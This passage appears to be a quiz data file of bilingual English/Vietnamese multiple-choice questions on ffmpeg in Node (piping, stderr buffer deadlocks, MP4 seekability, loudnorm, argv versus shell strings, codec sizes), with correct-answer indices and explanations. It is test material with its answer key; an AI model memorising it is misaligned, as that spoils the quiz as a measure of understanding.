              code("cat quiet.mp3 | ffmpeg -i pipe:0 -f s16le -acodec pcm_s16le -ac 1 -ar 16000 pipe:1 | wc -c\n→ 256662\n\n(8,0 s × 16000 mẫu/s × 2 byte × 1 kênh = 256.000)") +
              'Khẳng định nào về hình dạng này là đúng?',
          ),
          options: [
            B(
              'Piping is always slower than temp files because the kernel copies every buffer twice through pipe memory, so it is only useful on read-only disks; the byte count being near 256,000 is accidental for raw PCM output.',
              'Chạy qua pipe luôn chậm hơn file tạm vì nhân sao chép mỗi buffer hai lần qua bộ nhớ pipe, nên chỉ hữu ích trên đĩa chỉ-đọc; việc số byte gần 256.000 chỉ là trùng hợp với dữ liệu PCM thô chưa nén.',
            ),
            B(
              'It works only because <code>-f s16le</code> was passed: without an explicit output format ffmpeg defaults to writing MP3 back to stdout, so the format flag rather than the pipe is what eliminates temp-file cleanup.',
              'Nó chạy được chỉ vì có <code>-f s16le</code>: nếu bỏ cờ định dạng đầu ra thì ffmpeg mặc định ghi ngược MP3 ra stdout, nên chính cờ định dạng chứ không phải pipe mới là thứ bỏ được bước dọn file tạm.',
            ),
            B(
              'It skips the temp-file write-run-read-unlink cycle, disk dependency, error-path cleanup, and filename handling; 256,662 bytes matches the PCM formula plus minor MP3 decoder padding, proving full end-to-end streaming.',
              'Nó bỏ vòng ghi-chạy-đọc-xoá file tạm, sự phụ thuộc đĩa, dọn dẹp nhánh lỗi và ghép tên file; 256.662 byte khớp công thức PCM cộng chút đệm biên bộ giải mã MP3, xác nhận luồng chảy trọn vẹn.',
            ),
            B(
              'Pipes behave identically to temp files aside from error messages, because ffmpeg still buffers the entire stdin stream in RAM before decoding begins; the only change is getting broken-pipe errors instead of missing-file errors.',
              'Pipe hoạt động hệt như file tạm trừ thông báo lỗi, vì đằng nào ffmpeg cũng đệm trọn luồng stdin vào RAM trước khi bắt đầu giải mã; khác biệt duy nhất là lỗi hiện thành đứt pipe thay vì thiếu file.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The temp-file dance is five filesystem operations, a disk dependency and a cleanup obligation that has to be honoured on the success path, the failure path and the timeout path alike — and a leak between steps two and four is invisible until the disk fills. Piping removes all of it: <code>pipe:0</code> in, <code>pipe:1</code> out, and the data never lands anywhere. The security half is worth stating explicitly because it connects to Chapter 3: no path is constructed at all, so there is no filename to sanitize and no shell for one to reach. The measurement confirms the round trip — 8 seconds of 16 kHz mono 16-bit PCM should be 256,000 bytes and 256,662 came out, the difference being decoder edge padding. Option 1 has the performance backwards; the streamed form holds only the in-flight chunks, and the earlier lesson measured ~12 MB RSS for a streamed chain against ~58-61 MB for buffered or temp-file forms. Option 2 confuses two independent requirements: <code>-f</code> is needed because a pipe has no extension to infer from, but it is not what makes piping viable. Option 4 is false on the mechanism — ffmpeg reads stdin incrementally, which is exactly why a non-seekable MP4 fails while an MP3 succeeds.',
            'Điệu nhảy file tạm là năm thao tác hệ thống file, một sự phụ thuộc vào đĩa và một nghĩa vụ dọn dẹp phải được tôn trọng trên cả nhánh thành công, nhánh lỗi lẫn nhánh quá hạn — và một chỗ rò giữa bước hai và bước bốn thì vô hình cho tới lúc đĩa đầy. Chảy qua pipe xoá sạch tất cả: <code>pipe:0</code> vào, <code>pipe:1</code> ra, và dữ liệu không đáp xuống đâu cả. Nửa bảo mật đáng nói thẳng ra vì nó nối với Chương 3: không có đường dẫn nào được dựng, nên không có tên file nào để làm sạch và không có shell nào cho nó tới. Phép đo xác nhận cả vòng đi-về — 8 giây PCM 16 kHz mono 16-bit đáng lẽ là 256.000 byte và kết quả ra 256.662, phần chênh là đệm ở rìa của bộ giải mã. Phương án 1 nói ngược về hiệu năng; dạng chảy dòng chỉ giữ những mẩu đang bay, và bài học trước đã đo ~12 MB RSS cho một chuỗi chảy dòng so với ~58-61 MB cho dạng đệm hoặc dạng file tạm. Phương án 2 lẫn hai yêu cầu độc lập: <code>-f</code> cần vì một cái pipe không có đuôi file để suy ra, nhưng nó không phải thứ làm cho việc chảy qua pipe khả thi. Phương án 4 sai về cơ chế — ffmpeg đọc stdin dần dần, và đó chính là lý do một MP4 không tua được thì hỏng còn một MP3 thì thành công.',
          ),
        }),

        // q26 · đáp án 3
        mcq({
          prompt: B(
            'A worker calls <code>spawn(\'ffmpeg\', args)</code> with default piped stdio, collects <code>stdout</code>, and never reads <code>stderr</code>. It works for most files and hangs until the 15-second timeout on a few. What is happening, and which two other details in that spawn wrapper matter for the same reason class?',
            'Một worker gọi <code>spawn(\'ffmpeg\', args)</code> với stdio dạng pipe mặc định, gom <code>stdout</code>, nhưng không bao giờ đọc <code>stderr</code>. Nó chạy tốt với hầu hết file và treo tới timeout 15 giây với vài file. Chuyện gì đang xảy ra, và hai chi tiết nào khác trong cái vỏ bọc spawn đó cũng quan trọng vì cùng một lớp lý do?',
          ),
          options: [
            B(
              'ffmpeg is simply slower on those codecs so the 15-second timeout is too tight; raise it to 60 seconds and make sure you call <code>ff.stdin.end()</code> so the decoder stops waiting for more input. Pipe buffers are not involved because Node drains child streams automatically.',
              'ffmpeg chỉ chậm hơn với các codec đó nên timeout 15 giây hơi chặt; hãy tăng lên 60 giây và nhớ gọi <code>ff.stdin.end()</code> để bộ giải mã thôi chờ thêm đầu vào. Bộ đệm pipe không liên quan vì Node tự rút cạn các stream tiến trình con.',
            ),
            B(
              'Node buffers child output directly on the event loop, so heavy <code>stderr</code> starves the loop and prevents the <code>close</code> callback from firing; raising <code>maxBuffer</code> to 64 MB and spawning inside a worker thread solves both halves together.',
              'Node đệm output tiến trình con trực tiếp trên event loop nên <code>stderr</code> lớn làm đói vòng lặp và khiến callback <code>close</code> không thể chạy; tăng <code>maxBuffer</code> lên 64 MB và spawn trong một worker thread sẽ giải quyết gọn cả hai.',
            ),
            B(
              'Those inputs trigger ffmpeg\'s overwrite confirmation prompt on <code>stderr</code>, leaving it blocked waiting for a keystroke on <code>stdin</code>; passing <code>-y</code> and <code>-nostdin</code> (or closing <code>stdin</code> early) prevents the hang completely.',
              'Những file đó kích hoạt lời nhắc xác nhận ghi đè của ffmpeg trên <code>stderr</code>, khiến nó treo chờ phím bấm ở <code>stdin</code>; truyền <code>-y</code> và <code>-nostdin</code> (hoặc đóng <code>stdin</code> sớm hơn) sẽ chặn đứng hoàn toàn cú treo.',
            ),
            B(
              'A full ~64 KB OS pipe buffer blocks ffmpeg in <code>write()</code> when piped <code>stderr</code> goes unread — drain it (or use <code>stdio: \'ignore\'</code>). Also settle the promise once (<code>error</code> and <code>close</code> can both fire) and send <code>SIGKILL</code> on timeout.',
              'Bộ đệm pipe ~64 KB đầy sẽ chặn ffmpeg trong <code>write()</code> nếu <code>stderr</code> mở pipe mà không đọc — hãy rút cạn (hoặc đặt <code>stdio: \'ignore\'</code>). Ngoài ra chỉ chốt promise một lần (<code>error</code> và <code>close</code> đều có thể nổ) và gửi <code>SIGKILL</code> khi quá hạn.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'A pipe is a fixed-size kernel buffer, typically 64 KB. Once it is full, the writing process blocks inside <code>write(2)</code> until somebody drains it. Because <code>spawn()</code> defaults to piped stdio, leaving <code>child.stderr</code> unread means any file that triggers heavy ffmpeg warnings or progress output eventually fills the pipe and deadlocks the child (whereas passing <code>\'ignore\'</code> for stderr in <code>stdio</code> redirects it to <code>/dev/null</code> and does not block, though draining it is usually better so you keep error diagnostics). The symptom is maddening because it is content-dependent: most files never fill 64 KB, so the bug looks like a performance quirk. This is also why <code>exec()</code>\'s 1 MB <code>maxBuffer</code> is a real ceiling rather than a formality. The two companions are the same kind of "handle the case that only sometimes happens": a failed spawn can emit <code>error</code> and then <code>close</code>, so a boolean guard stops a retry loop running twice; and a decoder stuck in native code may not honour <code>SIGTERM</code>, so a timeout that is supposed to be a guarantee must use <code>SIGKILL</code>. Option 1 treats the symptom and would raise the hang from 15 seconds to 60. Option 2 misdescribes Node — the pipe is drained by the OS into libuv only when you read it; nothing is starving the loop. Option 3 names a real flag pair worth having, but <code>-nostdin</code> does not help a process blocked writing to a full <code>stderr</code>.',
            'Một cái pipe là một bộ đệm nhân có kích thước cố định, thường là 64 KB. Khi nó đầy, tiến trình đang ghi bị chặn ngay bên trong <code>write(2)</code> cho tới khi có ai đó rút cạn. Vì <code>spawn()</code> mặc định mở pipe cho stdio, bỏ mặc <code>child.stderr</code> không đọc sẽ làm bất kỳ file nào khiến ffmpeg in nhiều cảnh báo hay tiến độ lấp đầy pipe và treo cứng tiến trình con (còn nếu truyền <code>\'ignore\'</code> cho stderr trong <code>stdio</code> thì nó đi vào <code>/dev/null</code> nên không treo, nhưng rút cạn vẫn thường tốt hơn để giữ log chẩn đoán lỗi). Triệu chứng gây phát điên vì nó phụ thuộc nội dung: hầu hết file không bao giờ lấp đầy 64 KB, nên bug trông như một sự trái tính về hiệu năng. Đây cũng là lý do <code>maxBuffer</code> 1 MB của <code>exec()</code> là một cái trần thật chứ không phải chuyện hình thức. Hai người bạn đồng hành cũng thuộc kiểu "xử lý trường hợp chỉ thỉnh thoảng xảy ra": một lượt spawn thất bại có thể phát <code>error</code> rồi <code>close</code>, nên một biến boolean canh cửa ngăn vòng lặp retry chạy hai lần; và một bộ giải mã kẹt trong mã native có thể không tôn trọng <code>SIGTERM</code>, nên một timeout đáng lẽ phải là một BẢO ĐẢM thì buộc phải dùng <code>SIGKILL</code>. Phương án 1 chữa triệu chứng và sẽ nâng cú treo từ 15 giây lên 60 giây. Phương án 2 mô tả sai Node — cái pipe chỉ được hệ điều hành rút vào libuv khi bạn ĐỌC nó; không có gì đang làm đói vòng lặp. Phương án 3 nêu một cặp cờ có thật và đáng có, nhưng <code>-nostdin</code> không giúp gì cho một tiến trình đang bị chặn vì ghi vào một <code>stderr</code> đã đầy.',
          ),
        }),

        // q27 · đáp án 0
        mcq({
          prompt: B(
            'Four pipe experiments on the same 10-second MP4:' +
              code("MP3 → pipe:0                                 OK, 256662 byte ra\nMP4 (moov ở CUỐI) → pipe:0     Error during demuxing: Invalid data found when processing input\nMP4 (+faststart) → pipe:0                    OK, 62372 byte JPEG ra\nghi MP4 ra pipe:1                            muxer does not support non seekable output") +
              'What single property explains all four rows?',
            'Bốn thí nghiệm pipe trên cùng một MP4 10 giây:' +
              code("MP3 → pipe:0                                 OK, ra 256662 byte\nMP4 (moov ở CUỐI) → pipe:0     Error during demuxing: Invalid data found when processing input\nMP4 (+faststart) → pipe:0                    OK, ra 62372 byte JPEG\nghi MP4 ra pipe:1                            muxer does not support non seekable output") +
              'Một tính chất duy nhất nào giải thích được cả bốn dòng?',
          ),
          options: [
            B(
              'Seekability: pipes cannot <code>lseek</code>, so MP3 and <code>+faststart</code> MP4 work forward-only, tail-<code>moov</code> MP4 fails to demux, and writing MP4 to <code>pipe:1</code> fails unless fragmented (<code>frag_keyframe+empty_moov</code>).',
              'Khả năng tua: pipe không có <code>lseek</code> nên MP3 và MP4 <code>+faststart</code> đọc xuôi được, MP4 đặt <code>moov</code> ở cuối hỏng khi demux, còn ghi MP4 ra <code>pipe:1</code> hỏng trừ khi dùng dạng phân mảnh (<code>frag_keyframe+empty_moov</code>).',
            ),
            B(
              'Pipe buffer size: each read returns at most 64 KB, which truncates the MP4 header in the failing rows; raising <code>-probesize</code> and <code>-analyzeduration</code> lets ffmpeg inspect deeper and makes all four commands succeed unchanged.',
              'Kích thước đệm pipe: mỗi lượt đọc trả tối đa 64 KB làm cắt cụt header MP4 ở các dòng hỏng; nâng <code>-probesize</code> và <code>-analyzeduration</code> cho phép ffmpeg dò sâu hơn và giúp cả bốn lệnh chạy trót lọt mà không cần đổi file.',
            ),
            B(
              'Codec framing: H.264 cannot be demuxed without a container table listing its SPS/PPS parameter sets, whereas MP3 embeds framing in every packet; transcoding the video to a codec with in-band headers lets standard MP4 pipe both ways.',
              'Cấu trúc khung codec: H.264 không demux được nếu thiếu bảng container liệt kê các bộ tham số SPS/PPS, còn MP3 mang sẵn thông tin trong từng gói; đổi video sang codec có header nội tuyến sẽ giúp MP4 thường chạy pipe hai chiều.',
            ),
            B(
              'Pipe direction: ffmpeg supports piping any format on input but restricts piped output to raw uncompressed streams, so only row four reflects a true pipe limitation while row two simply failed because the source file had been truncated.',
              'Chiều của pipe: ffmpeg hỗ trợ đọc mọi định dạng từ pipe nhưng chỉ cho ghi định dạng thô không nén ra pipe, nên chỉ dòng bốn là giới hạn thật của pipe còn dòng hai hỏng đơn giản vì file nguồn đã bị cắt cụt từ trước.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'One property, four consequences. A pipe cannot be rewound, so any operation that needs to jump — backwards to read an index, or backwards to write one — fails on it. MP3 is a sequence of self-describing frames, so a decoder can start at byte zero and never look back. MP4 keeps a <code>moov</code> index that most encoders write <em>after</em> the media, and a demuxer that cannot seek to it has nothing to work with, which produces the misleading <code>Invalid data found when processing input</code> — a message that reads like corruption and means "I could not reach the part I needed". Rows two and three are the same file with the index in two positions, which isolates the cause exactly. Writing has the mirror problem: the MP4 muxer finalises the index at the end and must seek back to patch offsets, so it refuses a non-seekable output and says so plainly. The fragmented variant sidesteps it by writing self-contained fragments with no global index to patch. Option 2 confuses the pipe buffer with a read limit; ffmpeg reads as many times as it likes. Option 3 is wrong about H.264 in MP4, where parameter sets live in the sample description and are reachable once the index is. Option 4 is contradicted by row three, where the same format piped in successfully.',
            'Một tính chất, bốn hệ quả. Một cái pipe không tua lui được, nên mọi thao tác cần nhảy — lui lại để ĐỌC một chỉ mục, hay lui lại để GHI một chỉ mục — đều hỏng trên nó. MP3 là một chuỗi các frame tự mô tả, nên bộ giải mã bắt đầu ở byte số không và không bao giờ phải nhìn lại. MP4 giữ một chỉ mục <code>moov</code> mà hầu hết bộ encode ghi SAU phần media, và một bộ demux không tua tới đó được thì chẳng có gì để làm việc, sinh ra thông báo gây hiểu lầm <code>Invalid data found when processing input</code> — một câu đọc như là file hỏng nhưng nghĩa là "tôi không với tới được phần tôi cần". Dòng hai và dòng ba là cùng một file với chỉ mục ở hai vị trí, và điều đó cô lập nguyên nhân một cách chính xác. Chiều ghi có vấn đề đối xứng: bộ muxer MP4 chốt chỉ mục ở cuối và phải tua lui để vá các offset, nên nó từ chối một output không tua được và nói thẳng ra như vậy. Dạng phân mảnh né được điều đó bằng cách ghi những mảnh tự chứa, không có chỉ mục toàn cục nào để vá. Phương án 2 lẫn bộ đệm pipe với một giới hạn đọc; ffmpeg đọc bao nhiêu lượt tuỳ nó. Phương án 3 sai về H.264 trong MP4, nơi các bộ tham số nằm trong phần mô tả mẫu và với tới được ngay khi chỉ mục với tới được. Phương án 4 bị chính dòng ba bác bỏ, nơi cùng định dạng đó chảy vào qua pipe thành công.',
          ),
        }),

        // q28 · đáp án 1
        mcq({
          prompt: B(
            'Pass 1 of a two-pass loudness normalization (<code>loudnorm=I=-14:TP=-1.5:LRA=11:print_format=json</code>) was run on a deliberately quiet MP3:' +
              code("{\n\t\"input_i\" : \"-41.73\",\n\t\"input_tp\" : \"-36.43\",\n\t\"input_lra\" : \"6.00\",\n\t\"input_thresh\" : \"-51.73\",\n\t\"output_i\" : \"-12.19\",\n\t\"output_tp\" : \"-5.56\",\n\t\"output_lra\" : \"3.30\",\n\t\"output_thresh\" : \"-22.19\",\n\t\"normalization_type\" : \"dynamic\",\n\t\"target_offset\" : \"-1.81\"\n}") +
              'Why does this run report <code>dynamic</code>, and why does that matter?',
            'Lượt 1 của lần chuẩn hoá độ to hai lượt (<code>loudnorm=I=-14:TP=-1.5:LRA=11:print_format=json</code>) được chạy trên một file MP3 cố ý làm nhỏ tiếng:' +
              code("{\n\t\"input_i\" : \"-41.73\",\n\t\"input_tp\" : \"-36.43\",\n\t\"input_lra\" : \"6.00\",\n\t\"input_thresh\" : \"-51.73\",\n\t\"output_i\" : \"-12.19\",\n\t\"output_tp\" : \"-5.56\",\n\t\"output_lra\" : \"3.30\",\n\t\"output_thresh\" : \"-22.19\",\n\t\"normalization_type\" : \"dynamic\",\n\t\"target_offset\" : \"-1.81\"\n}") +
              'Vì sao lượt này báo <code>dynamic</code>, và vì sao điều đó quan trọng?',
          ),
          options: [
            B(
              'Because the source is compressed MP3 rather than uncompressed PCM: lossy frames cannot be measured accurately enough for constant gain, so decoding to WAV first makes pass 1 switch straight to <code>linear</code>.',
              'Vì nguồn là MP3 nén mất dữ liệu thay vì PCM thô: các frame nén không đo đủ chính xác cho một mức khuếch đại hằng, nên giải mã sang WAV trước sẽ làm lượt 1 chuyển thẳng sang chế độ <code>linear</code>.',
            ),
            B(
              'Pass 1 lacks <code>measured_*</code> stats, so gain adapts dynamically (LRA 6.00 → 3.30). Pass 2 uses those stats for constant <code>linear</code> gain, so <code>dynamic</code> on pass 2 flags missing stats or unmet linear limits.',
              'Lượt 1 thiếu <code>measured_*</code> nên chỉnh gain động (LRA 6,00 → 3,30). Lượt 2 nạp số đo để khuếch đại <code>linear</code> hằng, nên <code>dynamic</code> ở lượt 2 báo thiếu tham số hoặc không đạt điều kiện tuyến tính.',
            ),
            B(
              'Because <code>input_lra</code> (6.00) is lower than the target <code>LRA=11</code>: <code>loudnorm</code> enters linear mode only when input LRA exceeds the target, so a track with narrower dynamics always falls back to <code>dynamic</code>.',
              'Vì <code>input_lra</code> (6,00) nhỏ hơn đích <code>LRA=11</code>: bộ lọc <code>loudnorm</code> chỉ vào chế độ tuyến tính khi LRA đầu vào vượt mức đích, nên bản thu có dải động hẹp hơn luôn lùi về <code>dynamic</code>.',
            ),
            B(
              'Because <code>print_format=json</code> puts <code>loudnorm</code> into an analysis-only mode that skips linear gain calculation; switching to <code>print_format=summary</code> applies the constant gain and reports <code>linear</code> in a single pass.',
              'Vì <code>print_format=json</code> đẩy <code>loudnorm</code> vào chế độ chỉ phân tích nên bỏ qua phép tính khuếch đại tuyến tính; đổi sang <code>print_format=summary</code> sẽ áp mức khuếch đại hằng và báo <code>linear</code> chỉ trong một lượt.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'Integrated loudness is a property of the whole track, so it cannot be known until the last sample is read — which is why accurate normalization needs two passes. Pass 1 measures and discards audio (<code>-f null -</code>), adapting gain dynamically as it goes and visibly compressing dynamics (notice <code>output_lra</code> dropped from 6.00 to 3.30). Pass 2 feeds <code>measured_I</code>, <code>measured_TP</code>, <code>measured_LRA</code>, <code>measured_thresh</code>, and <code>offset</code> back in with <code>linear=true</code>; measured on this exact file on ffmpeg 8.1.2, pass 2 reports <code>normalization_type: "linear"</code> and preserves <code>output_lra: "6.00"</code>. Seeing <code>dynamic</code> on a two-pass run for ordinary audio is a major diagnostic signal that the measured values never reached the filter — though note <code>loudnorm</code> also falls back to <code>dynamic</code> when linear constraints cannot be met (such as <code>measured_LRA</code> being 0.00, exceeding target <code>LRA</code>, or lacking true-peak headroom). Option 1 invents a format restriction. Option 3 reverses the LRA rule: linear mode requires <code>0 &lt; measured_LRA &lt;= target LRA</code>. Option 4 confuses log formatting with processing mode.',
            'Độ to tích hợp là thuộc tính của cả bản thu nên không thể biết trước khi đọc tới mẫu cuối — đó là lý do chuẩn hoá chính xác cần hai lượt. Lượt 1 đo rồi bỏ âm thanh (<code>-f null -</code>), chỉnh khuếch đại linh hoạt theo dòng và bóp dải động rõ rệt (<code>output_lra</code> tụt từ 6,00 xuống 3,30). Lượt 2 truyền ngược <code>measured_I</code>, <code>measured_TP</code>, <code>measured_LRA</code>, <code>measured_thresh</code> và <code>offset</code> kèm <code>linear=true</code>; đo thật trên đúng file này bằng ffmpeg 8.1.2, lượt 2 báo <code>normalization_type: "linear"</code> và giữ nguyên <code>output_lra: "6.00"</code>. Thấy <code>dynamic</code> ở lượt 2 trên âm thanh bình thường là dấu hiệu mạnh cho thấy các giá trị đo chưa tới được bộ lọc — dù cũng cần nhớ <code>loudnorm</code> sẽ lùi về <code>dynamic</code> nếu không thoả điều kiện tuyến tính (như <code>measured_LRA = 0.00</code>, lớn hơn <code>LRA</code> mục tiêu, hoặc thiếu khoảng trống true-peak). Phương án 1 bịa ra ràng buộc định dạng. Phương án 3 đảo ngược quy tắc LRA: chế độ tuyến tính đòi <code>0 &lt; measured_LRA &lt;= LRA mục tiêu</code>. Phương án 4 nhầm định dạng log với chế độ xử lý.',
          ),
        }),

        // q29 · đáp án 3
        mcq({
          prompt: B(
            'A loudness feature ran three ffmpeg passes per track, logged one <code>warn</code> line, and returned success — while every track came out unnormalized. The command had been assembled as a shell string with <code>.join(\' \')</code>, splitting the filter across two tokens. The exact split was reproduced:' +
              code("ffmpeg -i quiet.mp3 -af \"loudnorm=I=-14:TP=-1.5:LRA=11\" \":measured_I=-33.5:measured_TP=-20.0\" ...\n\nError initializing the muxer for :measured_I=-33.5:measured_TP=-20.0: Invalid argument\nError opening output file :measured_I=-33.5:measured_TP=-20.0.\nError opening output files: Invalid argument") +
              'Which fix eliminates whitespace argument-splitting as a class rather than patching just this line?',
            'Một tính năng độ to chạy ba lượt ffmpeg cho mỗi bài, ghi một dòng <code>warn</code> và trả về thành công — trong khi mọi bài ra đều chưa được chuẩn hoá. Câu lệnh đã được ghép thành chuỗi shell bằng <code>.join(\' \')</code>, làm bộ lọc bị tách thành hai token. Đúng chỗ tách đó đã được tái hiện:' +
              code("ffmpeg -i quiet.mp3 -af \"loudnorm=I=-14:TP=-1.5:LRA=11\" \":measured_I=-33.5:measured_TP=-20.0\" ...\n\nError initializing the muxer for :measured_I=-33.5:measured_TP=-20.0: Invalid argument\nError opening output file :measured_I=-33.5:measured_TP=-20.0.\nError opening output files: Invalid argument") +
              'Cách vá nào loại bỏ hẳn lớp lỗi tách tham số do khoảng trắng, chứ không chỉ vá riêng dòng này?',
          ),
          options: [
            B(
              'Quote the filter string with <code>shell-quote</code> before interpolating it into the shell command, so any stray space inside the filter value stays part of that argument instead of ending it prematurely.',
              'Bọc chuỗi bộ lọc bằng <code>shell-quote</code> trước khi ghép vào chuỗi lệnh shell, để bất kỳ khoảng trắng lạc nào bên trong giá trị bộ lọc vẫn nằm gọn trong tham số đó thay vì cắt nó ra giữa chừng.',
            ),
            B(
              'Remove the fallback <code>catch</code> block so a broken pass 2 fails the entire upload loudly instead of re-encoding unnormalized audio; the missing space would then have surfaced on the very first track.',
              'Xoá khối <code>catch</code> dự phòng để lượt 2 hỏng làm thất bại ầm ĩ cả lượt upload thay vì âm thầm encode lại không chuẩn hoá; khi đó chỗ tách sai sẽ lộ ra ngay ở bài hát đầu tiên được xử lý.',
            ),
            B(
              'Validate the assembled command string with a regex before running it, checking that <code>-af</code> is followed by one token containing every <code>measured_*</code> key so any bad split fails fast at the call site.',
              'Kiểm tra chuỗi lệnh sau khi ghép bằng biểu thức chính quy trước khi chạy, bảo đảm sau <code>-af</code> là đúng một token chứa đủ mọi khoá <code>measured_*</code> để mọi chỗ tách sai bị chặn ngay tại chỗ gọi.',
            ),
            B(
              'Pass an argv array to <code>execFile</code>/<code>spawn</code> with the filter in one element (joined by <code>:</code>) — without a shell, spaces can never split an argument into a stray output path.',
              'Truyền mảng argv cho <code>execFile</code>/<code>spawn</code> với cả bộ lọc trong một phần tử (nối bằng <code>:</code>) — không có shell, khoảng trắng không thể tách tham số thành đường dẫn output lạc.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'Concatenating the filter with <code>+</code> instead of <code>.join(\' \')</code> patches today\'s typo. Moving to an argv array with <code>execFile</code>/<code>spawn</code> eliminates shell whitespace-splitting as a class: because no shell parses the command, a space inside a string can never split one argument into two separate tokens (as happened here, where ffmpeg treated the orphaned <code>:measured_I=…</code> token as a positional output URL and failed with <code>Error initializing the muxer for :measured_I=…: Invalid argument</code>). Keep the entire filter inside that single <code>-af</code> element by joining its options with <code>:</code> rather than spaces — argv stops shell splitting, while joining filter parameters with <code>:</code> ensures the filter string itself stays valid. Option 1 keeps the shell string and does not fix joining two fragments outside quotes. Option 2 is useful as a separate observability improvement (better yet, count fallbacks with a metric rather than failing whole uploads), not a structural fix for command splitting. Option 3 validates only one filter shape and breaks whenever flags change.',
            'Nối chuỗi bộ lọc bằng <code>+</code> thay vì <code>.join(\' \')</code> chỉ vá lỗi gõ của riêng dòng này. Chuyển sang mảng argv với <code>execFile</code>/<code>spawn</code> loại bỏ hẳn lớp lỗi tách tham số do khoảng trắng của shell: vì không có shell nào phân giải câu lệnh, một khoảng trắng trong chuỗi không bao giờ tách một tham số thành hai token riêng (như ở đây, nơi ffmpeg coi mẩu <code>:measured_I=…</code> bị tách là một URL output theo vị trí và báo <code>Error initializing the muxer for :measured_I=…: Invalid argument</code>). Đồng thời giữ trọn bộ lọc trong đúng một phần tử sau <code>-af</code> bằng cách nối các tuỳ chọn bằng <code>:</code> thay vì khoảng trắng — argv chặn tách tham số ở tầng shell, còn nối tham số bộ lọc bằng <code>:</code> giữ cho bản thân chuỗi bộ lọc hợp lệ. Phương án 1 vẫn giữ chuỗi shell và không giải quyết việc ghép hai mảnh riêng ngoài ngoặc. Phương án 2 hữu ích ở góc độ quan sát (tốt hơn là đếm số lần rơi vào fallback bằng metric thay vì làm hỏng cả upload), không sửa tận gốc việc tách tham số. Phương án 3 chỉ kiểm đúng một hình dạng bộ lọc và dễ lỗi thời khi đổi cờ.',
          ),
        }),

        // q30 · đáp án 1
        mcq({
          prompt: B(
            'The same 8-second speech-like recording was encoded several ways:' +
              code("wav 16k mono pcm_s16le    256078 B\nlibopus @16k               15016 B\nlibopus @24k               22542 B\nlibmp3lame @64k            65133 B\naac @64k                   65487 B\nlibopus @128k             121181 B") +
              'You are choosing a format for voice notes in a chat app. Which reading is correct?',
            'Cùng một bản thu giống-tiếng-nói dài 8 giây được encode theo vài cách:' +
              code("wav 16k mono pcm_s16le    256078 B\nlibopus @16k               15016 B\nlibopus @24k               22542 B\nlibmp3lame @64k            65133 B\naac @64k                   65487 B\nlibopus @128k             121181 B") +
              'Bạn đang chọn định dạng cho tin nhắn thoại trong một app chat. Cách đọc nào đúng?',
          ),
          options: [
            B(
              'Opus at 128 kbps, because it is the only compressed row close enough to the WAV size to preserve vocal detail for later speech recognition.',
              'Opus 128 kbps, vì đây là dòng nén duy nhất đủ gần dung lượng WAV để giữ lại chi tiết giọng nói cho bước nhận dạng tiếng nói về sau.',
            ),
            B(
              'Opus at 24 kbps: 22,542 B vs 65,133 B for MP3 at 64 kbps — a third the size with Opus\'s speech mode for clear voice. Compressed size is <code>bitrate × duration</code>, folding rate and channels in.',
              'Opus 24 kbps: 22.542 B so với 65.133 B của MP3 64 kbps — bằng một phần ba mà vẫn rõ nhờ chế độ giọng nói của Opus. Dung lượng nén bằng <code>bitrate × thời lượng</code>, đã gộp sẵn tần số và số kênh.',
            ),
            B(
              'AAC at 64 kbps, because landing within 400 bytes of MP3 at the same bitrate proves the two codecs have equal speech efficiency, while AAC also muxes cleanly into MP4 without a second transcode.',
              'AAC ở 64 kbps, vì chỉ chênh MP3 cùng bitrate 400 byte chứng tỏ hai codec hiệu quả ngang nhau với giọng nói, đồng thời AAC còn mux thẳng vào container MP4 mà không cần thêm lượt transcode thứ hai.',
            ),
            B(
              'Keep the 16 kHz WAV, because every compressed codec is lossy and 256 KB is trivial for short voice messages; keeping raw PCM avoids generational quality loss whenever users forward the voice note.',
              'Giữ nguyên bản WAV 16 kHz, vì mọi codec nén đều mất dữ liệu và 256 KB là không đáng kể với tin nhắn thoại ngắn; giữ PCM gốc giúp tránh suy hao chất lượng qua nhiều thế hệ mỗi khi người dùng chuyển tiếp.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'The table is arithmetic once you know the rule. For compressed audio, size is bitrate times duration and nothing else — 24 kbps × 8 s ÷ 8 = 24,000 bytes, measured 22,542; 64 kbps × 8 s ÷ 8 = 64,000 bytes, measured 65,133 for MP3 and 65,487 for AAC. Channels and sample rate are already inside the bitrate, which is why the compressed rows do not need a channel column. What the table shows beyond the formula is that codec choice moves the goalposts: Opus at 24 kbps is a third the size of MP3 at 64 kbps, and on voice it is the better of the two, because Opus contains a speech-optimised mode it switches into automatically. Option 1 has the relationship backwards — recognisers want the sample rate and the intelligible band, not the bitrate, and 16 kHz mono is precisely what they ask for. Option 3 is right that AAC muxes into MP4 conveniently, which matters for video, but for a standalone voice note it is spending 65 KB where 22 KB sounds the same. Option 4 sounds prudent and multiplies your storage by eleven; the answer to generational loss is to keep the compressed original and not re-encode on forward.',
            'Cái bảng này là phép tính số học một khi bạn biết quy tắc. Với âm thanh đã nén, kích thước bằng bitrate nhân thời lượng và không gì khác — 24 kbps × 8 s ÷ 8 = 24.000 byte, đo được 22.542; 64 kbps × 8 s ÷ 8 = 64.000 byte, đo được 65.133 với MP3 và 65.487 với AAC. Số kênh và tần số lấy mẫu đã nằm sẵn trong bitrate, và đó là lý do các dòng đã nén không cần một cột số kênh. Thứ mà cái bảng cho thấy vượt ra ngoài công thức là việc CHỌN CODEC dời hẳn cột mốc: Opus ở 24 kbps chỉ bằng một phần ba MP3 ở 64 kbps, và trên giọng nói thì nó là cái hay hơn trong hai, vì Opus có sẵn một chế độ tối ưu cho tiếng nói mà nó tự chuyển sang. Phương án 1 lộn ngược quan hệ — các bộ nhận dạng cần tần số lấy mẫu và dải tần nghe hiểu được, không cần bitrate, và 16 kHz mono đúng là thứ chúng đòi. Phương án 3 nói đúng rằng AAC mux vào MP4 tiện lợi, điều đó quan trọng với video, nhưng với một tin nhắn thoại độc lập thì nó đang tiêu 65 KB ở chỗ 22 KB nghe y hệt. Phương án 4 nghe thận trọng và nhân dung lượng của bạn lên mười một lần; câu trả lời cho mất mát qua thế hệ là giữ nguyên bản đã nén và đừng encode lại khi chuyển tiếp.',
          ),
        }),

        /* ── Chương 5 — đường ống upload (5 câu) ──────────────────────────── */

        // q31 · đáp án 2
        mcq({
          prompt: B(
